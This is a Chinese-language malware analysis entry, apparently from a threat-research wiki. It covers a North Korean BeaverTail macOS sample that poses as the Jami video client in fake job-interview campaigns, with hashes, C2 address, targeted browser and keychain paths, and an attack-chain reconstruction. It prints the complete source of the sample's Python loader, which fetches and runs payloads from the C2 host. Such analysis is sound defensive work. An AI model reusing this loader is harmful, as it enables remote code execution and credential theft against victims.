# [sample] APT_DPRK_BeaverTailJami_0f5f0a3a（朝鲜 BeaverTail 套件仿冒 Jami 视频客户端与 Python 加载器分析）

* **攻击类型**：APT 假面试社工与凭据窃密 · 仿冒开源视频会议软件 `Jami`、`MiroTalk.dmg` 诱饵与 Python 自动补依赖加载器
* **活跃时间与地区**：收录于 Objective-See 恶意样本归档（归档内 `readMe.txt` 关联 Objective-See `blog_0x7A` 与 Palo Alto Networks Unit 42 披露的朝鲜行为体针对求职者的双战役行动；原文未披露本单包样本独立对应的受害设备数与涉案金额）。
* **涉事软件与样本**：
  * **恶意家族与平台**：`BeaverTail` / macOS（关联朝鲜假面试招聘战役）。
  * **归档内全部成员**（`BeaverTail.zip`，共 4 项，原档案标注归档体积 21,294,939 字节，密码 `infect3d`）：
    * 主载荷 `BeaverTail/Jami`：770,832 字节 `x86_64` Mach-O（magic `cffaedfe07000001`，`ncmds=29`、`sym_count=173`，Qt 运行时，链接 `AGL`/`AppKit`/`DiskArbitration`/`IOKit`/`Metal`/`OpenGL`，无苹果代码签名 `signed=false`、`adhoc=false`、无证书与 Entitlements），SHA-256 `0f5f0a3ac843df675168f82021c24180ea22f764f87f82f9f77fe8f0ba0b7132`。
    * 配套磁盘镜像诱饵 `BeaverTail/MiroTalk.dmg`。
    * 跨平台 Python 加载器 `BeaverTail/downloader.py`（硬编码 `sType="5346"`、`gType="root"`）。
    * 参考说明 `BeaverTail/readMe.txt`。
  * **C2 服务器与载荷落地路径**：`http://95[.]164[.]17[.]24:1224`（`downloader.py` 内另保留注释地址 `10.10.51.212`）；次级载荷落地至 `~/.n2/pay` 与 `~/.n2/bow`。
  * **窃取目标路径**：`Google/Chrome/User Data`、`Google/Chrome`、`Application Support/BraveSoftware/Brave-Browser`、`/Library/Keychains/login.keychain-db`。
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/macOS/malicious_samples/raw_archives/BeaverTail_0f5f0a3ac843_BeaverTail.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/macOS/malicious_samples/payloads/BeaverTail_0f5f0a3ac843df67.bin`（归档包标注 SHA-256 `8ed5456b7c0fe10d7e4a5b9114207839bcd65f66729d63d89f2196150eeddcf0`）。

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：假技术面试招聘接触与仿冒视频会议客户端投递

* **行为序列与强迫交互**：
  1. 在朝鲜威胁行为体面向开发者与求职者的定向假面试战役中，攻击者以技术面试、项目沟通或视频接入为借口，向受害者投递仿冒开源视频会议软件 `Jami` 的可执行程序或 `MiroTalk.dmg` 安装镜像及配套脚本。
  2. 本地实测解包出的 `BeaverTail/Jami` 为基于 Qt 框架构建的 `x86_64` Mach-O 客户端伪装体，利用知名视频会议软件名称与桌面图形界面外观降低求职者戒心。
* **真实诱骗原话 / 界面文案**：原文及本单包静态字节中未披露面试官对话或聊天记录逐字文本（假面试招募背景源自关联战役公开报告）。

#### 阶段 2：无签名 Qt 客户端伪装与 Gatekeeper 绕过启动

* **行为序列与强迫交互**：
  1. `Jami` 二进制完全未签名（`signed=false`、`adhoc=false`），不包含任何苹果开发者证书、公证记录与 Entitlements，依赖目标用户手动通过「右键打开 / 仍要打开」等方式绕过 macOS Gatekeeper 拦截。
  2. 按 BeaverTail 同族公开动态行为记载，仿冒视频会议客户端常在启动或尝试加入会议时弹出错误或更新提示，进一步诱导用户执行命令或运行附属组件（注：本地静态提取字符串中未含该报错弹窗明文）。
* **真实诱骗原话 / 界面文案**：本单包静态二进制明文未提取到自绘弹窗逐字文案；据 BeaverTail 同族公开行为记载，启动或加入会议时常提示无法加入会议并诱导安装更新或编解码组件。

#### 阶段 3：Python 加载器自动补全依赖并拉取执行次级载荷

* **行为序列与强迫交互**：
  1. 套件配套脚本 `BeaverTail/downloader.py` 在执行时首先尝试导入 `requests` 模块；若目标主机缺少该第三方库，脚本自动调用 `pip install requests` 静默补齐运行依赖。
  2. 随后脚本根据 `platform.system()` 判断系统类型，在用户主目录下创建 `~/.n2` 隐藏目录，向 `http://95[.]164[.]17[.]24:1224/payload/5346/root` 发起请求下载次级载荷并写入 `~/.n2/pay`，通过 `subprocess.Popen` 拉起执行。
  3. 在 macOS（`Darwin`）环境下执行完第一阶段后以 `sys.exit(-1)` 退出；在 Windows/其他平台则会继续向 `/brow/5346/root` 下载第二阶段载荷至 `~/.n2/bow` 并以后台无窗口方式执行。
* **真实诱骗原话 / 界面文案**：本阶段在后台脚本中自动执行，无面向用户的界面文案。

#### 阶段 4：浏览器配置与系统钥匙串窃密及 C2 回传

* **行为序列与强迫交互**：
  1. 主载荷 `Jami` 二进制内硬编码多个高敏本地数据目录，包括 `Google/Chrome/User Data`、`Google/Chrome`、`Application Support/BraveSoftware/Brave-Browser` 以及 `/Library/Keychains/login.keychain-db`。
  2. 程序在本地定位并采集 Chrome/Brave 浏览器凭据、扩展钱包配置与系统钥匙串数据库，并向硬编码 C2 地址 `http://95[.]164[.]17[.]24:1224` 回传窃取数据（持久化机制未在静态提取字段中明文显现）。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段界面文案。

---

### 真实样本静态逆向与代码对抗特征

* **`BeaverTail/Jami` Mach-O 静态特征**：
  * 文件格式与体积：`x86_64` 架构 Mach-O（magic `cffaedfe07000001`），实测大小 `770,832` 字节，`ncmds=29`、`sym_count=173`。
  * 运行时与依赖框架：`Qt` 运行时，链接 `AGL`、`AppKit`、`DiskArbitration`、`IOKit`、`Metal`、`OpenGL`；`code_sig` 显示 `signed=false`、`adhoc=false`，无证书与 Entitlements。
  * 硬编码目标路径与 C2 字符串：`Google/Chrome/User Data`、`Google/Chrome`、`Application Support/BraveSoftware/Brave-Browser`、`login.keychain-db`、`hxxp://95[.]164[.]17[.]24:1224`。
* **`BeaverTail/downloader.py` 完整源码（56 行）**：
```python
import base64,platform,os,subprocess,sys
try:import requests
except:subprocess.check_call([sys.executable, '-m', 'pip', 'install', 'requests']);import requests

sType = "5346"
gType = "root"
ot = platform.system()
home = os.path.expanduser("~")
#host1 = "10.10.51.212"
host1 = "95.164.17.24"
host2 = f'http://{host1}:1224'
pd = os.path.join(home, ".n2")
ap = pd + "/pay"
def download_payload():
    if os.path.exists(ap):
        try:os.remove(ap)
        except OSError:return True
    try:
        if not os.path.exists(pd):os.makedirs(pd)
    except:pass

    try:
        if ot=="Darwin":
            # aa = requests.get(host2+"/payload1/"+sType+"/"+gType, allow_redirects=True)
            aa = requests.get(host2+"/payload/"+sType+"/"+gType, allow_redirects=True)
            with open(ap, 'wb') as f:f.write(aa.content)
        else:
            aa = requests.get(host2+"/payload/"+sType+"/"+gType, allow_redirects=True)
            with open(ap, 'wb') as f:f.write(aa.content)
        return True
    except Exception as e:return False
res=download_payload()
if res:
    if ot=="Windows":subprocess.Popen([sys.executable, ap], creationflags=subprocess.CREATE_NO_WINDOW | subprocess.CREATE_NEW_PROCESS_GROUP)
    else:subprocess.Popen([sys.executable, ap])

if ot=="Darwin":sys.exit(-1)

ap = pd + "/bow"

def download_browse():
    if os.path.exists(ap):
        try:os.remove(ap)
        except OSError:return True
    try:
        if not os.path.exists(pd):os.makedirs(pd)
    except:pass
    try:
        aa=requests.get(host2+"/brow/"+ sType +"/"+gType, allow_redirects=True)
        with open(ap, 'wb') as f:f.write(aa.content)
        return True
    except Exception as e:return False
res=download_browse()
if res:
    if ot=="Windows":subprocess.Popen([sys.executable, ap], creationflags=subprocess.CREATE_NO_WINDOW | subprocess.CREATE_NEW_PROCESS_GROUP)
    else:subprocess.Popen([sys.executable, ap])
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Objective-See Blog: BeaverTail Analysis（样本包内 `readMe.txt` 附带链接）](https://objective-see.org/blog/blog_0x7A.html)
  * [Palo Alto Networks Unit 42: Two Campaigns by North Korea Bad Actors Target Job Hunters（样本包内 `readMe.txt` 附带链接）](https://unit42.paloaltonetworks.com/two-campaigns-by-north-korea-bad-actors-target-job-hunters/)
  * 关联事件档案：`wiki/[APT攻击] APT Campaigns/[APT] FlexibleFerret与BeaverTail朝鲜假面试报错诱装macOS视频与更新窃密.md`
* **真实下载样本**：
  * `BeaverTail` `BeaverTail/Jami`（来源池：`ObjectiveSee_Archive`）
    * 完整 SHA-256：`0f5f0a3ac843df675168f82021c24180ea22f764f87f82f9f77fe8f0ba0b7132`（归档包标注 SHA-256：`8ed5456b7c0fe10d7e4a5b9114207839bcd65f66729d63d89f2196150eeddcf0`）
    * 本地样本总库路径：`样本总库_All_Samples/05_APT与其他_APT_and_Other/macOS/malicious_samples/raw_archives/BeaverTail_0f5f0a3ac843_BeaverTail.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/macOS/malicious_samples/payloads/BeaverTail_0f5f0a3ac843df67.bin`
    * 本地解包实体路径：`诱骗类调研wiki/corpus/samples/unpacked/0f5f0a3ac843df67/inner_extracted/0f5f0a3a_Jami`
